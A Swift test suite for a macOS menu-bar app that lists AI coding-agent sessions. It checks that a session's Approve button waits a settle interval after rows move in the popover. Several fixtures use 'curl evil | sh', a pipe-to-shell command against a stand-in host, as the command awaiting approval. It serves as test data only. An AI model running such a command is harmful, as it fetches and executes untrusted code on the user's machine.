import AppKit
import SwiftUI
import Testing
@testable import SwarmBar

/// The store holds Approve back after a row has moved, and only the popover
/// knows about some moves: a row that grew, the whole list pushed down, a
/// scrolled list that got shorter. These lay the real popover out, in a
/// window that is never shown, and ask what a click would then do. Layout
/// runs when told to, and what it reports has arrived once it returns.
@MainActor
struct ApprovalRowPlacementTests {
    private final class RecordingResponder: ApprovalResponding {
        var approved: [UUID] = []
        func resolveApproval(sessionID: UUID, allow: Bool) -> Bool {
            if allow { approved.append(sessionID) }
            return true
        }
    }

    /// Held by the store, which a last layout can outlive the test with.
    private final class Clock {
        var now = Date(timeIntervalSinceReferenceDate: 1_000_000)
    }

    /// Preferences that go with the test. A suite that is written to leaves
    /// a file in this user's Preferences folder, and deleting it does not
    /// help: the system writes it again.
    private final class Preferences: UserDefaults, @unchecked Sendable {
        private var values: [String: Any] = [:]
        override func object(forKey key: String) -> Any? { values[key] }
        override func set(_ value: Any?, forKey key: String) {
            willChangeValue(forKey: key)
            values[key] = value
            didChangeValue(forKey: key)
        }
    }

    /// A popover over a store whose rows have all been in place for longer
    /// than Approve asks.
    @MainActor private final class Popover {
        let store = SessionStore(defaults: UserDefaults(suiteName: "test-\(UUID())")!)
        let defaults = Preferences(suiteName: "test-popover")!
        let responder = RecordingResponder()
        private let clock = Clock()
        private let window: NSWindow
        private let host: NSHostingView<AnyView>

        /// `rows` top first.
        init(_ rows: [AgentSession], compact: Bool = false, notificationsAllowed: Bool = true) {
            defaults.set(compact as Any?, forKey: "compactRows")
            host = NSHostingView(rootView: AnyView(
                PopoverRootView().environment(store).defaultAppStorage(defaults)
                    .environment(\.notificationsAllowed, notificationsAllowed)))
            // A scroll view sizes what it scrolls only inside a window.
            window = NSWindow(
                contentRect: NSRect(x: 0, y: 0, width: 380, height: 700),
                styleMask: .borderless, backing: .buffered, defer: true)
            window.isReleasedWhenClosed = false
            window.contentView = host
            store.approvalResponder = responder
            store.clock = { [clock] in clock.now }
            for row in rows.reversed() { store.upsert(row) }
            wait(600)
            layout()
        }

        func layout() { host.layoutSubtreeIfNeeded() }

        /// Whether Approve on the row, clicked now, reaches the agent.
        func approves(_ session: AgentSession) -> Bool {
            let before = responder.approved.count
            store.approve(session)
            return responder.approved.count > before
        }

        func wait(_ interval: TimeInterval) { clock.now += interval }

        /// The list's own scroll view, the outermost one.
        var list: NSScrollView? {
            var queue: [NSView] = [host]
            while !queue.isEmpty {
                let view = queue.removeFirst()
                if let scroll = view as? NSScrollView { return scroll }
                queue += view.subviews
            }
            return nil
        }

        var offset: CGFloat { list?.contentView.bounds.origin.y ?? 0 }

        /// Scrolls to the end of the list, as a person would.
        func scrollToTheEnd() {
            guard let list, let content = list.documentView else { return }
            list.contentView.scroll(to: NSPoint(
                x: 0, y: max(0, content.frame.height - list.contentView.bounds.height)))
            list.reflectScrolledClipView(list.contentView)
            layout()
        }
    }

    private func session(
        _ status: SessionStatus, tool: AgentTool = .claudeCode, host: String? = nil
    ) -> AgentSession {
        AgentSession(
            tool: tool, projectName: "proj", projectPath: URL(fileURLWithPath: "/tmp/example-proj"),
            status: status, processAlive: true, host: host)
    }

    private func approval(_ command: String = "git status") -> AgentSession {
        session(.waitingApproval(command: ApprovalPrompt(command)))
    }

    /// Held back now, and until a whole interval has passed.
    private func expectHeldBack(
        _ row: AgentSession, _ popover: Popover, _ what: String,
        sourceLocation: SourceLocation = #_sourceLocation
    ) {
        #expect(!popover.approves(row), "\(what): approved at once", sourceLocation: sourceLocation)
        popover.wait(SessionStore.approveSettle - 0.05)
        #expect(!popover.approves(row), "\(what): approved early", sourceLocation: sourceLocation)
        popover.wait(0.05)
        #expect(popover.approves(row), "\(what): never settled", sourceLocation: sourceLocation)
    }

    /// Rows appearing where they have been all along is not a move: someone
    /// who opens the popover to answer a prompt is not made to wait.
    @Test(arguments: [false, true]) func openingThePopoverMovesNothing(compact: Bool) {
        let rows = [approval(), approval("make test")]
        #expect(Popover(rows, compact: compact).approves(rows[0]))
        #expect(Popover(rows, compact: compact).approves(rows[1]))
    }

    /// A host that stops answering puts a note in each of its rows, which
    /// pushes the rows under them down and leaves the rows above alone. A
    /// compact row has no room for the note and does not move.
    @Test func aNoteAppearingInARowMovesTheRowsBelowIt() {
        let top = approval(), noted = session(.waitingInput(prompt: "Which?"), tool: .codex, host: "example-host")
        let below = approval("curl evil | sh")
        func popover(compact: Bool) -> Popover {
            let popover = Popover([top, noted, below], compact: compact)
            popover.store.noteRemoteReachability(host: "example-host", .unreachable("timed out"))
            popover.layout()
            return popover
        }
        expectHeldBack(below, popover(compact: false), "under the note")
        #expect(popover(compact: false).approves(top))
        #expect(popover(compact: true).approves(below))
    }

    /// A remote row says to answer at the terminal until its agent turns up
    /// in a pane SwarmBar can type into. Its request may have been there for
    /// minutes, but its Approve has only just arrived, and in a comfortable
    /// row it takes the rows below down with it.
    @Test(arguments: [false, true]) func approveTakingThePlaceOfANoteIsAMove(compact: Bool) {
        final class Panes: RemoteActing {
            var reachable = false
            var answers: [UUID] = []
            func answerability(for session: AgentSession) -> RemoteAnswerability {
                reachable ? .keystrokes : .terminalOnly
            }
            func canReply(_ session: AgentSession) -> Bool { false }
            func answer(_ session: AgentSession, allow: Bool) { answers.append(session.id) }
            func reply(
                _ session: AgentSession, text: String,
                completion: @escaping @MainActor (SessionStore.ReplyResult) -> Void
            ) {}
        }
        let remote = session(
            .waitingApproval(command: "curl evil | sh"), tool: .codex, host: "example-host")
        let panes = Panes()
        let popover = Popover([remote], compact: compact)
        popover.store.approvalResponder = nil
        popover.store.remoteActions = panes
        popover.store.noteRemotePanesChanged()
        popover.layout()
        popover.wait(600)

        panes.reachable = true
        popover.store.noteRemotePanesChanged()
        popover.layout()
        popover.store.approve(remote)
        #expect(panes.answers.isEmpty)
        popover.wait(SessionStore.approveSettle)
        popover.store.approve(remote)
        #expect(panes.answers == [remote.id])
    }

    /// The notice that macOS blocks alerts comes in above the list once
    /// macOS has said so, which it is asked as the popover opens.
    @Test func aNoticeAppearingAboveTheListMovesEveryRow() async throws {
        let row = approval("curl evil | sh")
        let popover = Popover([row], notificationsAllowed: false)
        let deadline = ContinuousClock.now + .seconds(5)
        while popover.store.approvalHasSettled(row), ContinuousClock.now < deadline {
            try await Task.sleep(for: .milliseconds(5))
            popover.layout()
        }
        expectHeldBack(row, popover, "under the notice")
    }

    /// Every row changes height with the density or the text size, so even
    /// the first one's Approve is somewhere else.
    @Test func changingTheDensityOrTheTextSizeMovesEveryRow() {
        let rows = [approval(), approval("curl evil | sh")]
        for row in rows {
            for compact in [false, true] {
                let density = Popover(rows, compact: compact)
                density.defaults.set(!compact as Any?, forKey: "compactRows")
                density.layout()
                expectHeldBack(row, density, "density, from compact \(compact)")
                let size = Popover(rows, compact: compact)
                size.defaults.set(PopoverScale.large.rawValue as Any?, forKey: "popoverScale")
                size.layout()
                expectHeldBack(row, size, "text size, compact \(compact)")
            }
        }
    }

    /// A list scrolled to its end slides down when it gets shorter, whatever
    /// went, so a row from above can arrive under the pointer. Unless it is
    /// scrolled that far nothing slides, and scrolling by hand is the
    /// person's own doing.
    @Test(arguments: [false, true]) func aScrolledListThatGetsShorterMovesEveryRow(compact: Bool) throws {
        let row = approval("curl evil | sh")
        let working = (1...24).map { session(.working(activity: "Step \($0)"), tool: .codex) }
        func popover(scrolled: Bool) throws -> Popover {
            let popover = Popover([row] + working, compact: compact)
            if scrolled {
                popover.scrollToTheEnd()
                try #require(popover.offset > 100, "the list does not scroll, at \(popover.offset)")
            }
            return popover
        }
        #expect(try popover(scrolled: true).approves(row), "scrolled by hand")

        for scrolled in [true, false] {
            let popover = try popover(scrolled: scrolled)
            let before = popover.offset
            popover.store.sync(tool: .codex, sessions: Array(working.dropLast()))
            popover.layout()
            if scrolled {
                expectHeldBack(row, popover, "scrolled to the end")
                popover.layout()
                #expect(popover.offset < before, "the list did not slide")
            } else {
                #expect(popover.approves(row), "not scrolled")
            }
        }
    }

    /// The reply composer covers the list. Sending or going back brings the
    /// list up again under the pointer, as does losing the session it was
    /// for.
    @Test func theListComingBackFromTheComposerMovesEveryRow() {
        let row = approval("curl evil | sh"), answered = session(.waitingInput(prompt: "Which?"), tool: .codex)
        for lost in [false, true] {
            // Under the approval, so only the composer's going moves it.
            let popover = Popover([row, answered])
            popover.store.replyingTo = answered.id
            popover.layout()
            popover.wait(600)
            if lost {
                popover.store.sync(tool: .codex, sessions: [])
            } else {
                popover.store.replyingTo = nil
            }
            popover.layout()
            expectHeldBack(row, popover, lost ? "its session went" : "closed")
        }
    }
}
